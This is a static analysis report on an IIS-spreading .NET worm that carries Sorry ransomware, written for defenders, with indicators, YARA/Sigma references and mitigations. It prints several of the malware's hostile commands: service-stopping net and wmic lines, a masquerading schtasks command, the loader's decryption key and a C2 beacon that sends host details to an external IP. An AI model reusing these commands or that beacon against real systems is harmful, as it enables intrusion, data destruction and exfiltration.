+++
date = '2026-12-30T21:27:12-05:00'
draft = false
title = 'NemesIIS and Sorry: Analysis of an IIS Worm Carrying Ransomware'
+++

Static analysis of a .NET worm that spreads across IIS servers and deploys the `.sorry1` variant of the Sorry ransomware. No sample was executed.

## Contents

1. [Summary](#1-summary)
2. [Samples](#2-samples)
3. [Execution chain](#3-execution-chain)
4. [Worm: `DiagScanner`](#4-worm-diagscanner)
5. [Privilege escalation to SYSTEM](#5-privilege-escalation-to-system)
6. [MSBuild loader](#6-msbuild-loader)
7. [Encryptor: `FileEncryptor20`](#7-encryptor-fileencryptor20)
8. [Cryptography](#8-cryptography)
9. [C2 communication](#9-c2-communication)
10. [Evasion and traces](#10-evasion-and-traces)
11. [Missing capabilities and unused code](#11-missing-capabilities-and-unused-code)
12. [Comparison with public reporting](#12-comparison-with-public-reporting)
13. [MITRE ATT&CK](#13-mitre-attck)
14. [Indicators](#14-indicators)
15. [Detection](#15-detection)
16. [Mitigation](#16-mitigation)
17. [Limitations](#17-limitations)

---

## 1. Summary

These are **two .NET programs that work together**: a worm that spreads across IIS servers and, embedded inside it, the Sorry encryptor. Both were recovered in full from the memory of an `MSBuild.exe` process.

- **It is an autonomous worm.** It scans, checks, exploits and copies itself without receiving commands. It has no target list and no C2 of its own.
- **It does not need SYSTEM to spread.** If privilege escalation fails, it still scans, limited to 4,096 IPs or 5 minutes per run. **A server with no encrypted files may be attacking others.**
- **The encryption is well implemented.** It uses AES-256-GCM with one key per file, protected with RSA-2048. No flaw was found that would allow decryption without the attacker's private key.
- **The "secure delete" is partial.** For files larger than 1 MiB, it only overwrites the beginning. Part of the original content may remain on disk (section 7.5).
- **`131.162.125[.]43:80` is the C2.** It is hardcoded in the encryptor.
- **There is no code to steal files, install persistence or delete shadow copies (VSS).**
- **The worm keeps a log of its victims** in `wdi_<PID>.dat` (section 4.7).

---

## 2. Samples

### 2.1 M1: worm and container

| Field | Value |
|---|---|
| Assembly name | `single_any.dll`; main class `DiagScanner` |
| Name on disk | `C:\Windows\Temp\wdi_cache.tmp` |
| Size | 248,832 bytes |
| MD5 | `591c6e01f62d523feaec752b933d8315` |
| SHA-1 | `b0b8ab6f405c25943ae3208b1ffbd7c71b8997d4` |
| SHA-256 | `e7bea68d7ee0b08f254b920dc8778c4c68a7202bd93668f9a061e940943c1377` |
| Format | PE32 .NET, AnyCPU, CLR `v2.0.50727` |
| Compile time | 2026-12-22 05:31:24 UTC (from the header; can be forged) |
| MVID | `8074fec9-78c0-47e1-9006-015433d7bb3c` |
| `.text` entropy | 6.59 |
| References | `mscorlib` 2.0, `System`, `System.Core` 3.5, `System.Web`, `System.Management` |
| Resource | `payload.bin`: encrypted M2 |

### 2.2 M2: encryptor

| Field | Value |
|---|---|
| Assembly name | `FileEncryptor20`, version 0.0.0.0; class `WindowsUpgrade.Upgrade` |
| Size | 57,344 bytes |
| MD5 | `bcbe8526514446a0f183523214336cbc` |
| SHA-1 | `6cc269de7892132a4fa82faafc7ab835faf33cb0` |
| SHA-256 | `20dc52cb416bc338441d1465c4bd79a8f32150b938fbfb859fda58d3b9154acd` |
| Compile time | 2026-12-18 13:02:36 UTC (same caveat) |
| MVID | `3b5aa18e-8da2-48b6-9dd1-c538b0bd0f2b` |
| On disk | Never in cleartext; only encrypted, as `payload.dat` |

### 2.3 M3 and M4: intermediate pieces

| Sample | Size | SHA-256 | Value as an indicator |
|---|---|---|---|
| **M3** `payload.dat` / `payload.bin` | 57,360 | `bea7ace722060914e9f9f88c16638071168d05811385b84c791c763e232949c0` | Good: identical on every host with this version |
| **M4** loader compiled by MSBuild | 8,192 | Varies per host | Low: it is compiled on each host and is a memory image |

**Verified relationship:** decrypting M3 with the key embedded in M1 yields M2, byte for byte.

M1 and M2 were in memory **in file format, not mapped**, because `Assembly.Load(byte[])` keeps the original array. That is why their hashes are valid. They were decompiled with ILSpy.

Targeting .NET 2.0 is no accident: the same binary loads in both .NET 3.5 and 4.x applications. Neither program is obfuscated; class and method names are intact.

---

## 3. Execution chain

```text
GET / twice: is it IIS or ASP.NET?
  └─ tries up to 58 paths with VB.NET code
       └─ 200 and two markers → GET with M1 in the body
            └─ w3wp.exe: Assembly.Load and CreateInstance('D')
                 └─ DiagBootstrap: lock, copies wdi_cache.tmp
                      ├─ diag_fb thread: waits 20 s
                      │    └─ no SYSTEM → limited scan: 4,096 IPs or 5 min
                      └─ Updater: already an administrator?
                           ├─ no → EfsPotato, SweetPotato, GodPotato
                           │        └─ schtasks: DeviceHealth scheduled task as SYSTEM
                           └─ yes → direct
                                └─ MSBuild.exe project.xml
                                     ├─ M2: encrypts
                                     └─ M1: scans with no limit → starts over
```

Encryption and scanning **run in parallel** in the same `MSBuild.exe` process.

| Process | Identity | What it runs |
|---|---|---|
| `w3wp.exe` | IIS application pool | M1: startup, privilege escalation and limited scan |
| `schtasks.exe` | SYSTEM, using the stolen token | Creates the scheduled task |
| `MSBuild.exe` | SYSTEM, launched by the Task Scheduler | M4, M2 and M1 with the full scan |

---

## 4. Worm: `DiagScanner`

### 4.1 Startup

The constructor of class `D` is the entry point. It calls `DiagBootstrap.Prepare()`, which:

1. Uses the process temp directory as its working folder, normally `C:\Windows\Temp`.
2. **Checks whether another copy of the worm is already running as SYSTEM.** That copy updates the `wdi_host.sys` file every 5 seconds as a heartbeat. If the file was modified less than 45 seconds ago, the new copy exits to avoid duplicating the work.
3. Opens `wdi_host.lock` with exclusive access. If it cannot, it exits.
4. Retrieves its own bytes from `HttpContext.Items`, from the AppDomain data or from `wdi_cache.tmp`.
5. Saves `wdi_cache.tmp` and starts the `diag_fb` thread.

**Requirement:** if the host lacks the .NET 4 `MSBuild.exe` and `csc.exe`, it logs `NO MSBUILD/` and neither escalates nor encrypts. The unprivileged scan still goes ahead.

`Updater` then prepares the privilege escalation and logs the result to `nemesis_url\main_<PID>.txt`.

### 4.2 Scan order and speed

| Parameter | Value in the code |
|---|---|
| Threads | 64 |
| Port | 80 only |
| Connection timeout | 700 ms |
| Order | Local subnets → `192.168.0.0/16` → `172.16.0.0/12` → `10.0.0.0/8` |
| Skipped | Addresses ending in `.0` and `.255`, its own IPs and addresses already visited |
| Passes | One |

The theoretical speed against unresponsive targets is 64 / 0.7 = **91.4 IPs per second**. Covering some 17.9 million addresses takes about 54 hours.

It does not include public ranges, unless one of the host's interfaces is in one.

### 4.3 Unprivileged scan

This is the most important behavior for containment. The `diag_fb` thread waits 20 seconds for a SYSTEM copy to appear. If none does, it runs the same scan as the IIS user:

```csharp
addressSource = new BudgetedSource(addressSource, 4096, 300000, stopOnSys: true);
```

- Limit: 4,096 addresses or 300,000 ms.
- It stops if a SYSTEM copy appears.
- **Each new exploitation of the same server gives it another chance to scan.**

### 4.4 Target selection

`ScanOne` applies five filters in order. Each step leaves a line in the log:

| Step | Condition | Log |
|---|---|---|
| 1 | Port 80 accepts the connection | `[tcp]` |
| 2 | Any header contains `microsoft-iis` or `asp.net` | `[web]` |
| 3 | Responds to a second `GET /` | `[err] alive` on failure |
| 4 | One of the 58 paths executes the test code | `[path]` |
| 5 | Sends M1; the response is 200 or 500 | `[req]` and `[ok]` |

**How to interpret `[ok]`:** step 5 is only reached if step 4 worked. So **every `[ok]` line proves that the server executed attacker code**, but not that it ended up infected:

- `st=200`: the load finished without errors. Compromise is very likely.
- `st=500`: there was an error while loading. It may be an antivirus block, but the worm still counts it as `[ok]`.

### 4.5 ASP.NET exploitation

The pattern is consistent with **CVE-2026-142748 (NemesIIS)**. The URL combines:

1. A cookieless session segment, `(X(A))`, which ASP.NET strips before processing the path. **It does not appear in the IIS logs.**
2. VB.NET code of up to 430 characters, with random case, smart quotes and the U+2028 separator instead of line breaks.
3. A relative path to an `.aspx` page that already exists on the server. The ASP.NET compiler incorporates the code into that page.

**Paths it tries**, in this order:

| Order | Path | Reason |
|---|---|---|
| 1 | `Chanjet/TPlusStd/…/GrantImportData.aspx` | Chanjet T+, a Chinese accounting product |
| 2 | `Windows/WinSxS/…tsportalwebpart…17763.1…/Default.aspx` | Windows Server 2019 component |
| 3 | `Windows/WinSxS/…tsportalwebfeed…17763.1…/WebFeed.aspx` | Windows Server 2019 component |
| 4 to 58 | Mostly `Windows/WinSxS/…netfx4-aspnet_webadmin…/default.aspx` | .NET 4 administration pages, in several versions and for x86, amd64 and arm64 |

The `WinSxS` pages ship with Windows. **The server does not need to publish any vulnerable application.**

The test prints two random markers and the user, and calls `HttpRuntime.UnloadAppDomain()`. That call restarts the application, so **the worm can get in its own way**: if another infected host attacks the same server during privilege escalation, it cuts off the attempt in progress.

Timeouts: 5 seconds per path, 30 in total and 20 to send M1.

### 4.6 Network profile

- It uses TCP sockets directly, not `HttpClient`.
- It sends M1 as the **body of a `GET` request**, with `Content-Type: application/octet-stream`. This is highly anomalous.
- The `Accept` header has three random characters followed by `/*`.
- It rotates between three `User-Agent` strings. One is inconsistent and useful for detection: **`Chrome/118.0.0.0` together with `Edg/120.0.0.0`**.

### 4.7 Control files

| File | Content | Forensic value |
|---|---|---|
| `wdi_cache.tmp` | Full M1 | Sample |
| `wdi_host.lock` | PID, account and time | First execution |
| `wdi_host.rdy` | Marker that the SYSTEM copy is ready | Successful privilege escalation |
| `wdi_host.sys` | `pid= acct= t=`, every 5 seconds. **It is text, not a driver** | Last heartbeat |
| `wdi_<PID>.log` | All events | Every IP with port 80 open |
| **`wdi_<PID>.dat`** | Only `[ld]`, `[run]`, `[ok]` and `[fin]` | **Exact list of victims** |

```text
[run] pid= acct= admin= tag= len= mode= own=      tag=svc: SYSTEM · tag=fb: unprivileged
[ok]  <host> -> <ip>:80 st=<HTTP code>
[fin] pid= acct= tag= n= tcp= web= ok=            scan totals
```

---

## 5. Privilege escalation to SYSTEM

Running as the IIS user, which normally holds `SeImpersonatePrivilege`, it tries three renamed public tools:

| Order | Log | Namespace | Tool | Technique |
|---|---|---|---|---|
| 1 | `tool_efs` | `DeviceCore` | EfsPotato | `EfsRpcOpenFileRaw` over the `c681d488-d850-11d0-8c52-00c04fd90f7e` interface, with a fake `srvsvc` named pipe |
| 2 | `tool_sweet` | `DeviceBoost` | SweetPotato | COM; BITS CLSID `4991D34B-80A1-4291-83B6-3328366B9097` by default |
| 3 | `tool_god` | `DeviceKit` | GodPotato and SharpToken | RPC/DCOM; named pipe `\\.\pipe\DeviceKit\pipe\epmapper` |

**Each tool gets 25 seconds** (50 checks, 500 ms apart) for the success marker to appear. After that, it moves on to the next one.

The only thing they do with the token is create a scheduled task:

```text
schtasks.exe /Create /TN "\Microsoft\Windows\DeviceHealth\D<10 hex>" /XML "C:\ProgramData\DeviceHealth_<10 hex>\task.xml" /F
```

`task.xml` declares `Microsoft` as the author, `Device Health` as the description, the `S-1-5-18` account, immediate execution on registration and the hidden attribute.

If the process is already an administrator, `RunDirect` launches MSBuild with no scheduled task or tools. **In that case, `w3wp.exe` would be the parent process of `MSBuild.exe`.**

The `H_<6 hex>` folder holds `parent.txt`, `work.txt`, `host.txt`, `marker.txt`, `payload.txt` and the logs of each tool.

---

## 6. MSBuild loader

`project.xml` contains an inline task (`CodeTaskFactory`). MSBuild, signed by Microsoft, compiles and runs that C# code. The code was recovered in full from memory. In short, it:

1. Writes `DeviceHealth_marker_<id>.txt` with the user.
2. Continues only if it is an administrator or SYSTEM.
3. Decrypts `payload.dat` with Rijndael-CBC and loads M2 in memory.
4. Loads `wdi_cache.tmp` and calls `DiagScanner.Start` in a background thread: **the scan starts**.
5. Creates `WindowsUpgrade.Upgrade` in another thread: **encryption starts**.
6. Deletes `payload.dat`, `project.xml` and `task.xml`, and removes the scheduled task.
7. Deletes the folder and the marker 3 seconds later.
8. Stays in `Thread.Sleep(Timeout.Infinite)`.

```text
Key (Base64): EhWsZaLaw2jJhVA2OGdD1/qJEHRsG0mj2+0FBlr23iQ=
IV  (Base64): Ytx7zwsZZ8I7JkWehhG9YA==
```

This key **only protects the encryptor**. It is of no use for the victims' files.

Because of step 8, `MSBuild.exe` stays asleep indefinitely after encryption. **It does not survive a reboot.**

---

## 7. Encryptor: `FileEncryptor20`

### 7.1 Flow

1. Creates the `Global\WinPng` mutex. If it already exists, it reports `repeat` to the C2 and exits.
2. Tries to stop SQL Server and MySQL.
3. Generates the session RSA key pair and encrypts the private key.
4. Reports `init`.
5. Walks the drives **three times**, once per extension group, and reports at the end of each group.
6. Reports `completed` and stops IIS.

### 7.2 Services

```text
net.exe  stop MSSQLSERVER
wmic.exe service where "name like 'mssql%'" call stopservice
wmic.exe service where "name like 'mysql%'" call stopservice
```

Each command gets **5 seconds**; after that, the malware kills the process.

At the end it runs `iisreset /stop` and stops `W3SVC`, `FTPSVC`, `MSFTPSVC`, `SMTPSVC`, `NNTPSVC`, `AppHostSvc`, `WMSvc`, `MsDepSvc`, `IISADMIN`, `WAS` and `aspnet_state`. The code does not indicate why.

### 7.3 What it encrypts

**Source:** first, the SQL Server paths it reads from the registry (`SQLDataRoot`, `SQLPath`, `DefaultData`, `DefaultLog`, `BackupDirectory`). Then, every **fixed and network** drive visible to the account.

| Group | Extensions | Examples |
|---|---|---|
| 1 | 30 | `.mdf`, `.ldf`, `.ndf`, `.bak`, `.sql`, `.dmp`, `.accdb`, `.sqlite`, and files with no extension |
| 2 | 69 | `.docx`, `.xlsx`, `.pdf`, `.txt`, `.jpg`, `.dwg`, `.psd` |
| 3 | 359 | `.zip`, `.log`, `.config`, `.aspx`, `.vmdk`, `.vhdx`, `.pst`, `.kdbx`, `.pfx` |

The counts are list entries; some are repeated. `.exe` and `.dll` are not included. A file whose extension is all digits is treated as having no extension.

**It does not encrypt** paths containing, among others, `:\windows\`, `\appdata`, `\java\jdk`, `\program files\vmware\`, or folders named `programdata`, `boot`, `recovery`, `perflogs`, `intel`, `node_modules`, `.git` or `system volume information`. Nor does it follow symlinks or reparse points. **`Program Files` and `inetpub` are encrypted.**

### 7.4 How each file is processed

```text
report.xlsx
  │ 1. creates report.xlsx.tmpab and writes the encrypted version there
  │ 2. checks size and structure
  │ 3. report.xlsx        → report.xlsx.tmpac
  │ 4. report.xlsx.tmpab  → report.xlsx.sorry1
  └ 5. overwrites part of .tmpac and deletes it
```

- The original is kept until the encrypted copy has been checked. The check covers **structure**, not content.
- If interrupted, `Recover` resumes the process or rolls back the change. **A `.tmpac` left on disk is the original file**, possibly with a damaged beginning.
- If another program has the file locked, it is not encrypted.
- The `README.md` ransom note is written only during group 1, which is why it appears before encryption finishes.

### 7.5 Partial deletion of the originals

`SecureDelete` writes random data only at the beginning of the file and then deletes it:

| Original size | Bytes overwritten |
|---|---|
| Up to 1 MiB | All |
| Over 1 and up to 50 MiB | The first 1 MiB |
| Over 50 and up to 100 MiB | The first 10 MiB |
| Over 100 MiB | The first 30 MiB |

The rest stays on disk until Windows reuses that space, so **part of the larger files may be recoverable**. The beginning is lost, and in many formats that is where the index lives: text files and logs fare better than compressed documents. On SSDs or virtual disks there may be nothing left.

---

## 8. Cryptography

### 8.1 Key hierarchy

```text
RSA-2048 master key (public key in the code; private key held by the attacker)
  └─ protects → RSA-2048 session key (one per run, private key never on disk in cleartext)
       └─ protects → AES-256 file key (32 random bytes, one per file)
            └─ AES-256-GCM in 64 KiB blocks
```

| Element | Implementation |
|---|---|
| Randomness | `RNGCryptoServiceProvider`, the Windows secure generator |
| RSA | PKCS#1 v1.5, in 245-byte chunks for the private key |
| AES | `RijndaelManaged` in ECB as the base; hand-written GCM |
| Nonce | 12 bytes: 4 zero bytes and a 64-bit counter starting at 0 |
| AAD | None |
| Authentication tag | 16 bytes per block |

**Is reusing nonce 0 in every file an exploitable flaw?** No. In GCM the problem is reusing a nonce **with the same key**, and here every file has its own.

**Other points reviewed:**

- The blocks do not indicate which one is last and are not bound to the header. It is an integrity flaw; it does not reveal content.
- PKCS#1 v1.5 is an old padding scheme, but without a padding oracle there is no practical attack.
- The session private key is encrypted together with `|host|MD5(host data)` and its copies are wiped from memory.
- The key is created with `PersistKeyInCsp = false`, so that Windows does not store it in a key container.

### 8.2 `.sorry1` format

| Offset | Size | Content |
|---|---|---|
| 0 | 1 | `FF` |
| 1 | 4 | `00 00 08 00`: length 2,048, big-endian |
| 5 | 2,048 | Session private key, encrypted with the master key |
| 2,053 | 4 | `00 00 01 00`: length 256 |
| 2,057 | 256 | AES file key, encrypted with RSA |
| 2,313 | variable | Repeated: length (4) + ciphertext + tag (16) |
| end | 4 | `00 00 00 00` |

```text
encrypted size = original size + 2,317 + 20 × ⌈original size / 65,536⌉
```

**Files are encrypted in full**, not intermittently. The structure was verified on real encrypted files.

The 2,048-byte block identifies the run: it is identical in every file encrypted by it. **It can be used to group files by source server**, for example on a file share.

### 8.3 Can it be decrypted?

**Not in practice.** It would take the attacker's master private key or the session private key, and the encryptor wipes its copies of the latter at the start. It is worth keeping the `.sorry1` files in case a decryptor becomes available.

---

## 9. C2 communication

Only the encryptor uses it. The worm does not communicate with any external server.

```http
GET /login.php HTTP/1.1
Host: qq.com
Connection: close
User-Agent: Firefox-<status>|<host>|<user>|<CPU>|<CLR version>|<admin>|<IP>,<IP>,
```

- Fixed destination: `131.162.125[.]43:80`, over a TCP socket. **The `Host: qq.com` header is fake**: a filter that trusts it would see a well-known site.
- Statuses: `init`, `group: N failures/successes fail/succ`, `completed` and `repeat`.
- It waits up to 15 seconds and **does not read the response**. It cannot receive commands.
- **If the connection fails, encryption continues.** Blocking this IP does not stop the damage, but it does expose infected hosts.
- It reveals the hostname, user, IP addresses and number of files to the attacker.

---

## 10. Evasion and traces

| Technique | Detail | What it leaves behind |
|---|---|---|
| Fileless / in-memory execution | `Assembly.Load(byte[])` for M1 and M2 | Visible to AMSI with .NET 4.8 and a compatible Windows version |
| LOLBin | `MSBuild.exe` with an inline task | 4688, command line and TaskScheduler event 200 |
| Masquerading | `DeviceHealth`, `wdi_host.sys`, `WindowsUpgrade` | Fixed paths that are easy to hunt for |
| Random case and U+2028 | Evades simple URL signatures | Event 1309 with the code, if compilation fails |
| Cleanup | Deletes the scheduled task, folder and marker in about 3 seconds | Events 106 and 141; remnants in the MFT and USN |
| Host header spoofing | `qq.com` | Destination IP in the firewall |

It does not check for virtual machines, debuggers or sandboxes, and it does not exclude any countries or languages. **Nor does it try to disable the antivirus.**

---

## 11. Missing capabilities and unused code

### 11.1 What it does not do

The network, process, registry and service calls in both programs were reviewed:

| Capability | Result |
|---|---|
| Data exfiltration | **There is no code that sends file contents.** The encryptor only sends status; the worm only sends itself |
| Persistence | No services, `Run` keys or permanent scheduled tasks |
| Shadow copy deletion | No `vssadmin`, `wmic shadowcopy`, `wbadmin` or `bcdedit` |
| Event log clearing | Not present |
| Credential theft | Not present |
| Spreading over SMB, RDP, WMI or SSH | Not present. It only uses HTTP over port 80 |

**Scope:** this describes only these two programs, not other tools the attacker may use.

### 11.2 Code present but not reached by this version

- `InjectStage`: looks for an `inject.bin` resource that **is not included**.
- `Token` and `Parent`: alternative privilege escalation with a named pipe, `cmd /c`, the files `high_<pid>.txt`, `recv.log` and `elevated.txt`, and the event `Local\Eebf4ce401ed5`.
- Process injection into `notepad.exe` via WMI.
- `EnableAv`: sets `DisableRealtimeMonitoring` to **false**, meaning it would *enable* Defender. The reason is unknown.
- An encryptor test mode, limited to `C:\test\`.

This points to a project under development that reuses public tools. **If `high_*.txt` or `recv.log` appear, it is a different version.**

---

## 12. Comparison with public reporting

| Aspect | Unit 42 / Seqrite | These samples |
|---|---|---|
| Extension | `.sorry` | `.sorry1` |
| `payload.dat` | 53,264 bytes | 57,360 bytes |
| `project.xml` | 2,617 bytes | 3,053 bytes |
| Lateral movement | Unit 42 states it did not observe any | **Built-in worm, `DiagScanner`** |
| Privilege escalation | EfsPotato and GodPotato, in other activity | EfsPotato, SweetPotato and GodPotato in the same execution chain |
| C2 servers | `143.198.171[.]155`, `198.211.104[.]54` | `131.162.125[.]43` |
| In common | Tox ID, `FileEncryptor20`, `DeviceHealth`, `H_*`, `nemesis_url`, `.tmpab`, `.tmpac` | The same |

**Likely, with one very strong clue: this is the publicly reported version with the worm added.** Seqrite's `project.xml` is 436 bytes smaller than the one in this variant, and the block that loads `wdi_cache.tmp` and calls `DiagScanner` is **exactly 436 bytes** long. The published version was not available for a line-by-line comparison.

**On attribution:** the Chanjet T+ check, `Host: qq.com` and the mention of `taobao.com` in the note suggest familiarity with the Chinese ecosystem. These elements are easy to imitate. **They do not allow the attack to be attributed.**

---

## 13. MITRE ATT&CK

| Tactic | Technique | In the code |
|---|---|---|
| Initial Access | T1190 Exploit Public-Facing Application | ASP.NET code injection |
| Execution | T1053.005 Scheduled Task | `DeviceHealth` scheduled task |
| Execution | T1047 WMI | `wmic service … stopservice` |
| Privilege Escalation | T1134.001 Token Impersonation | Three *Potato* tools |
| Defense Evasion | T1620 Reflective Code Loading | `Assembly.Load(byte[])` |
| Defense Evasion | T1127.001 MSBuild | Inline task |
| Defense Evasion | T1027.004 Compile After Delivery | `vbc.exe`, `csc.exe` |
| Defense Evasion | T1027.013 Encrypted/Encoded File | `payload.dat` in Rijndael-CBC |
| Defense Evasion | T1140 Deobfuscate/Decode Files | Decryption in `project.xml` |
| Defense Evasion | T1036.004 / .005 Masquerading | `DeviceHealth`, `wdi_host.sys` |
| Defense Evasion | T1070.004 / .009 Indicator Removal | Deletes the folder and scheduled task |
| Discovery | T1046 Network Service Discovery | Port 80 scan |
| Discovery | T1016 System Network Configuration | Interfaces and netmasks |
| Discovery | T1082 / T1033 System / User Discovery | Data sent to the C2 |
| Discovery | T1083 File and Directory Discovery | Drive traversal |
| Lateral Movement | T1210 Exploitation of Remote Services | Same exploit, on the internal network |
| Lateral Movement | T1570 Lateral Tool Transfer | M1 in the `GET` body |
| Command and Control | T1071.001 Web Protocols | `GET /login.php` |
| Impact | T1486 Data Encrypted for Impact | AES-256-GCM |
| Impact | T1489 Service Stop | SQL, MySQL and IIS |
| Impact | T1485 Data Destruction | Overwrites and deletes originals |

---

## 14. Indicators

### SHA-256 hashes

```text
e7bea68d7ee0b08f254b920dc8778c4c68a7202bd93668f9a061e940943c1377  worm (wdi_cache.tmp)
20dc52cb416bc338441d1465c4bd79a8f32150b938fbfb859fda58d3b9154acd  encryptor (memory only)
bea7ace722060914e9f9f88c16638071168d05811385b84c791c763e232949c0  payload.dat
```

### Network

```text
131.162.125[.]43:80    GET /login.php · Host: qq.com · User-Agent: Firefox-{init|group|completed|repeat}
GET with a ~249 KB body and Content-Type application/octet-stream
User-Agent with both Chrome/118.0.0.0 and Edg/120.0.0.0
```

### Host

```text
C:\Windows\Temp\wdi_cache.tmp
C:\Windows\Temp\wdi_host.{lock,rdy,sys}
C:\Windows\Temp\wdi_<PID>.{log,dat}
C:\Windows\Temp\H_<6 hex>\
C:\Windows\Temp\nemesis_url\main_<PID>.txt
C:\ProgramData\DeviceHealth_<10 hex>\{task.xml,project.xml,payload.dat}
C:\ProgramData\DeviceHealth_marker_<10 hex>.txt
Task      \Microsoft\Windows\DeviceHealth\D<10 hex>
Mutex     Global\WinPng
Pipe      \\.\pipe\DeviceKit\pipe\epmapper
Threads   diag_fb, diag_hb, nemes_admin, nemes_external
Files     *.sorry1, *.tmpab, *.tmpac
Tox       7584478F2ACF7AA64AFFAA5A6D486B83706F1602B2C2617A60287B1FB12E9A284B369A2AD0F4
```

The temp folder depends on the account. It is also worth searching the `Temp` folders of the service profiles.

---

## 15. Detection

### 15.1 YARA

Four rules in [`sorry.yar`](sorry.yar), for files and memory. Test results:

| Set | Result |
|---|---|
| M1, M2 and the `MSBuild.exe` process dump | Detected |
| M4, loader | Detected by the worm rule, because it invokes the worm |
| 9 real `.sorry1` files | 9 out of 9 |
| `project.xml` and `task.xml` rebuilt from the code | Detected. They are 3,053 and 2,392 bytes, **the same as the originals** |
| 26,577 legitimate Linux and .NET files | 0 false positives |

They have not been tested against a Windows installation. YARA does not detect M3 because it is encrypted: search for it by hash.

### 15.2 Sigma

Three rules in [`sorry_sigma.yml`](sorry_sigma.yml): child processes of `w3wp.exe`, MSBuild with a project in `ProgramData`, and creation of `wdi_*` files. **They have not been tested in a SIEM.** Adapt them to your platform's fields and measure false positives before enabling them.

### 15.3 Priority

| Signal | Stage | Confidence |
|---|---|---|
| `GET` with a body larger than 240 KB to IIS | Delivery | High |
| Defender 1116 with AMSI as the source in `w3wp.exe` | Delivery | High |
| `w3wp.exe` launches `schtasks.exe` | Privilege escalation | High |
| Event 106 with `\DeviceHealth\D` | Privilege escalation | Very high |
| MSBuild as SYSTEM with a project in `ProgramData` | Loader | Very high |
| A server contacts more than 100 IPs on port 80 within 5 minutes | Propagation | High |
| Connection to the C2 `131.162.125[.]43` | Encryption in progress | Very high, but late |

**Common mistake:** alerting only when `w3wp.exe` launches `MSBuild.exe`. In the usual path, the parent process is the Task Scheduler.

---

## 16. Mitigation

### Permanent

1. **Install the December 8, 2026 .NET Framework update** and reboot the server.
2. Block port 80 traffic between servers that do not need it.
3. Keep the antivirus active, with .NET 4.8 and a Windows version that supports AMSI.
4. Remove IIS where it is not used. The targeted pages ship with Windows: removing the application is not enough.

### Temporary, only while patching

| Measure | Why it works | Limitation |
|---|---|---|
| Remove the `Server` and `X-Powered-By` headers, and any other containing `ASP.NET` | Without them, the worm discards the server at step 2 | Fixes nothing; another version may ignore it |
| Reject URLs with U+2028 (`%E2%80%A8`) or with `(X(` segments | They are necessary parts of its request | Test with applications that use cookieless sessions |
| Reject `GET` requests with a body | Prevents delivery of M1 | The test code would still execute |

**Creating the mutex or control files as a "vaccine" is not recommended.** Although the code honors them, they would leave false traces for investigators, and a new version would avoid them.

---

## 17. Limitations

- The behavior was inferred from the code; the malware was not executed.
- The code is a decompilation: variable names come from the decompiler and there may be minor differences from the original.
- Compile times can be forged.
